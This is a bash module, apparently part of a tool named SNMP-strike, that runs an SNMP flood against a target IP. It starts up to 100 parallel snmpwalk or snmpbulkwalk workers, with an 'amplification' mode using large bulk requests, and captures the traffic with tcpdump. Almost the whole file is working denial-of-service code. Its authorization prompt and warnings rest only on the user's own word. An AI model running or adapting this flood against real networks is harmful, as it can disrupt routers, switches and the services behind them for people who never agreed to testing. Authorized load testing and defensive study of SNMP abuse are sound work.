#!/bin/bash
# core/attack_engine.sh
# Authors: Ransc0rp1on & V3CTARUS
# Version: 2.0.0

if [ -f "/etc/arch-release" ]; then
    IS_ARCH=true
else
    IS_ARCH=false
fi

_MODULE_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
_PROJECT_DIR="$(cd "$_MODULE_DIR/.." && pwd)"
source "$_MODULE_DIR/../lib/terminal.sh"
source "$_MODULE_DIR/../lib/network.sh"

# Global process tracking (only processes started by this tool)
ATTACK_PID=""
TCPDUMP_PID=""
TERMINAL_PID=""
ATTACK_RUNNING=false

# Function to launch SNMP flood/stress test
launch_snmp_flood() {
    local target=$1
    local community=$2
    local threads=$3
    local version=$4
    local duration=$5
    local amplification=$6
    local interface=$7
    local capture_file

    # snmpbulkwalk only supports SNMPv2c; fall back for v1.
    if [ "$amplification" = "true" ] && [ "$version" = "1" ]; then
        warning_msg "Amplification requires SNMPv2c (snmpbulkwalk). Using SNMPv2c."
        version="2c"
    fi

    draw_header "SNMP STRESS TEST"
    info_msg "Target: $target | Community: $community"
    info_msg "Workers: $threads | Duration: $duration seconds"
    info_msg "SNMP Version: $version | Amplification: $amplification"
    info_msg "Interface: $interface"

    umask 077
    mkdir -p "$_PROJECT_DIR/outputs"
    chmod 700 "$_PROJECT_DIR/outputs" 2>/dev/null || true
    capture_file="$_PROJECT_DIR/outputs/capture_$(date +%s)_$$.pcap"

    start_traffic_capture "$interface" "$capture_file"
    start_traffic_visualization "$interface" "$target"

    ATTACK_RUNNING=true

    # Start workers in their own session/process group so they can be stopped
    # together via the tracked process-group ID. Values are passed through the
    # environment and are never interpolated into shell code.
    env SNMP_TARGET="$target" SNMP_COMMUNITY="$community" SNMP_THREADS="$threads" \
        SNMP_VERSION="$version" SNMP_AMPLIFICATION="$amplification" SNMP_DURATION="$duration" \
        setsid bash -c '
            end=$((SECONDS + SNMP_DURATION))
            pids=""
            for ((i=0; i<SNMP_THREADS; i++)); do
                (
                    while [ "$SECONDS" -lt "$end" ]; do
                        if [ "$SNMP_AMPLIFICATION" = "true" ]; then
                            timeout 3 snmpbulkwalk -v "$SNMP_VERSION" -c "$SNMP_COMMUNITY" -Cn0 -Cr100 "$SNMP_TARGET" .1.3.6 >/dev/null 2>&1
                        else
                            timeout 3 snmpwalk -v "$SNMP_VERSION" -c "$SNMP_COMMUNITY" "$SNMP_TARGET" .1.3.6.1.2.1.1 >/dev/null 2>&1
                        fi
                    done
                ) &
                pids="$pids $!"
            done
            wait $pids 2>/dev/null
        ' >/dev/null 2>&1 &

    ATTACK_PID=$!
    info_msg "Worker group started (PGID: $ATTACK_PID)"

    monitor_attack "$duration" "$threads" "$target" "$capture_file"
}

# Start traffic capture for the current run.
start_traffic_capture() {
    local interface=$1
    local output_file=$2

    if [ ! -d "/sys/class/net/$interface" ]; then
        error_msg "Interface $interface not found!"
        return 1
    fi

    tcpdump -i "$interface" -w "$output_file" "udp port 161" >/dev/null 2>&1 &
    TCPDUMP_PID=$!
    info_msg "Traffic capture started (PID: $TCPDUMP_PID)"
    info_msg "Capturing to: $output_file"
    return 0
}

# Start traffic visualization in a new terminal when a graphical one exists.
start_traffic_visualization() {
    local interface=$1
    local target=$2
    local cmd='echo "SNMP-strike Traffic Visualization for $1 (Ctrl+C to close)"; if [ "$(id -u)" -eq 0 ]; then exec tcpdump -i "$2" -n "udp port 161 and host $1"; else exec sudo tcpdump -i "$2" -n "udp port 161 and host $1"; fi'

    if [ ! -d "/sys/class/net/$interface" ]; then
        error_msg "Interface $interface not found!"
        return 1
    fi

    local terminals=("xterm" "gnome-terminal" "konsole" "terminator" "xfce4-terminal" "lxterminal" "alacritty")
    local found_terminal=""
    if [ -n "${DISPLAY:-}" ] || [ -n "${WAYLAND_DISPLAY:-}" ]; then
        local term
        for term in "${terminals[@]}"; do
            if command -v "$term" &>/dev/null; then
                found_terminal="$term"
                break
            fi
        done
    fi

    if [ -z "$found_terminal" ]; then
        TERMINAL_PID=""
        info_msg "Live traffic will be shown via the capture file in this terminal."
        return 0
    fi

    case "$found_terminal" in
        "xterm")
            xterm -title "SNMP-strike Traffic Visualization" -e bash -c "$cmd" _ "$target" "$interface" &
            ;;
        "gnome-terminal")
            gnome-terminal --title="SNMP-strike Traffic Visualization" -- bash -c "$cmd" _ "$target" "$interface" &
            ;;
        "konsole")
            konsole --title "SNMP-strike Traffic Visualization" -e bash -c "$cmd" _ "$target" "$interface" &
            ;;
        "terminator")
            terminator --title="SNMP-strike Traffic Visualization" -e bash -c "$cmd" _ "$target" "$interface" &
            ;;
        "xfce4-terminal")
            xfce4-terminal --title="SNMP-strike Traffic Visualization" -e bash -c "$cmd" _ "$target" "$interface" &
            ;;
        "lxterminal")
            lxterminal --title="SNMP-strike Traffic Visualization" -e bash -c "$cmd" _ "$target" "$interface" &
            ;;
        "alacritty")
            alacritty --title "SNMP-strike Traffic Visualization" -e bash -c "$cmd" _ "$target" "$interface" &
            ;;
    esac

    TERMINAL_PID=$!
    info_msg "Traffic visualization started in $found_terminal (PID: $TERMINAL_PID)"
    return 0
}

# Stop only processes started by this tool (no global pkill).
stop_attack() {
    if [ "$ATTACK_RUNNING" = false ] && [ -z "$ATTACK_PID" ] && [ -z "$TCPDUMP_PID" ] && [ -z "$TERMINAL_PID" ]; then
        return 0
    fi

    ATTACK_RUNNING=false

    if [ -n "$ATTACK_PID" ]; then
        kill -TERM -- "-$ATTACK_PID" 2>/dev/null || true
        kill -TERM "$ATTACK_PID" 2>/dev/null || true
        wait "$ATTACK_PID" 2>/dev/null || true
        ATTACK_PID=""
        success_msg "Stress test workers stopped"
    fi

    if [ -n "$TCPDUMP_PID" ]; then
        kill -INT "$TCPDUMP_PID" 2>/dev/null || true
        wait "$TCPDUMP_PID" 2>/dev/null || true
        TCPDUMP_PID=""
        success_msg "Traffic capture stopped"
    fi

    if [ -n "$TERMINAL_PID" ]; then
        kill -TERM "$TERMINAL_PID" 2>/dev/null || true
        wait "$TERMINAL_PID" 2>/dev/null || true
        TERMINAL_PID=""
        success_msg "Traffic visualization stopped"
    fi
    return 0
}

# Monitor stress test progress
monitor_attack() {
    local duration=$1
    local threads=$2
    local target=$3
    local capture_file=$4
    local start_time=$SECONDS
    local progress=0 elapsed pkts

    while [ "$progress" -lt 100 ] && [ "$ATTACK_RUNNING" = true ]; do
        elapsed=$((SECONDS - start_time))
        if [ "$duration" -gt 0 ]; then
            progress=$((elapsed * 100 / duration))
        else
            progress=100
        fi
        [ "$progress" -gt 100 ] && progress=100

        if [ -t 1 ]; then
            clear
        fi
        draw_header "STRESS TEST IN PROGRESS"
        echo -e "  Target: ${NEON_CYAN}$target${NC}"
        echo -e "  Duration: ${YELLOW}$elapsed/$duration seconds${NC}"
        echo -e "  Workers: ${NEON_GREEN}$threads${NC}"
        echo -e "  Capture File: ${BLUE}$capture_file${NC}"
        echo
        draw_bar_chart "$progress" 100 "Progress"

        if [ -f "$capture_file" ] && [ "$elapsed" -gt 3 ]; then
            echo -e "\n${CYAN}Recent packets captured:${NC}"
            tcpdump -r "$capture_file" -n -c 5 "udp port 161" 2>/dev/null | \
            while IFS= read -r line; do
                echo -e "  ${YELLOW}$line${NC}"
            done
        fi
        sleep 1
    done

    if [ "$ATTACK_RUNNING" = true ]; then
        stop_attack
        success_msg "Stress test completed"

        if [ -f "$capture_file" ]; then
            echo -e "\n${CYAN}Capture file summary:${NC}"
            pkts=$(tcpdump -r "$capture_file" -n "udp port 161" 2>/dev/null | wc -l)
            echo -e "  Total packets captured: ${NEON_GREEN}$pkts${NC}"
        fi
    fi
}

# Run DoS/stress test with strict input validation and authorization gate.
run_dos_attack() {
    local target=$1
    local community=$2
    local threads=50 version="2c" duration=60 amplification="false" interface
    local custom_threads custom_version custom_duration amp_choice custom_interface

    if ! validate_ip "$target"; then
        error_msg "Invalid target IP: $target"
        return 1
    fi
    if ! validate_community_string "$community"; then
        error_msg "Invalid community string."
        return 1
    fi
    interface=$(get_default_interface)

    warning_msg "Stress/DoS testing can disrupt network devices and services."
    warning_msg "Only proceed on systems for which you have explicit written authorization."
    if ! confirm_action "Do you confirm you are authorized to test $target?"; then
        info_msg "Test cancelled."
        return 1
    fi

    printf 'Number of workers [default: 50, max 100]: '
    read -r custom_threads || return 1
    [ -n "$custom_threads" ] && threads="$custom_threads"
    if ! validate_integer "$threads" 1 100; then
        error_msg "Workers must be an integer between 1 and 100."
        return 1
    fi

    printf 'SNMP version (1|2c) [default: 2c]: '
    read -r custom_version || return 1
    [ -n "$custom_version" ] && version="$custom_version"
    if [[ ! "$version" =~ ^(1|2c)$ ]]; then
        error_msg "SNMP version must be 1 or 2c."
        return 1
    fi

    printf 'Duration in seconds [default: 60, max 300]: '
    read -r custom_duration || return 1
    [ -n "$custom_duration" ] && duration="$custom_duration"
    if ! validate_integer "$duration" 1 300; then
        error_msg "Duration must be an integer between 1 and 300 seconds."
        return 1
    fi

    printf 'Enable amplification? (y/n) [default: n]: '
    read -r amp_choice || return 1
    if [ "$amp_choice" = "y" ] || [ "$amp_choice" = "Y" ]; then
        amplification="true"
    fi

    printf 'Network interface [default: %s]: ' "$interface"
    read -r custom_interface || return 1
    [ -n "$custom_interface" ] && interface="$custom_interface"
    if [[ ! "$interface" =~ ^[a-zA-Z0-9_.:-]+$ ]] || [ ! -d "/sys/class/net/$interface" ]; then
        error_msg "Invalid or unknown network interface: $interface"
        return 1
    fi

    if [ "$amplification" = "true" ] && ! command -v snmpbulkwalk &>/dev/null; then
        error_msg "snmpbulkwalk not found (required for amplification)."
        return 1
    fi

    if ! command -v snmpwalk &>/dev/null; then
        if [ "$IS_ARCH" = true ]; then
            error_msg "snmpwalk not found. Install with: sudo pacman -S net-snmp"
        else
            error_msg "snmpwalk not found. Install with: sudo apt install snmp"
        fi
        return 1
    fi

    if ! command -v tcpdump &>/dev/null; then
        if [ "$IS_ARCH" = true ]; then
            error_msg "tcpdump not found. Install with: sudo pacman -S tcpdump"
        else
            error_msg "tcpdump not found. Install with: sudo apt install tcpdump"
        fi
        return 1
    fi

    if ! confirm_action "Launch authorized stress test against $target for ${duration}s with ${threads} workers?"; then
        info_msg "Test canceled"
        return 1
    fi

    launch_snmp_flood "$target" "$community" "$threads" "$version" "$duration" "$amplification" "$interface"
}

if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    umask 077
    trap stop_attack EXIT INT TERM
    echo "This module is normally invoked through snmp-strike.sh." >&2
    exit 1
fi
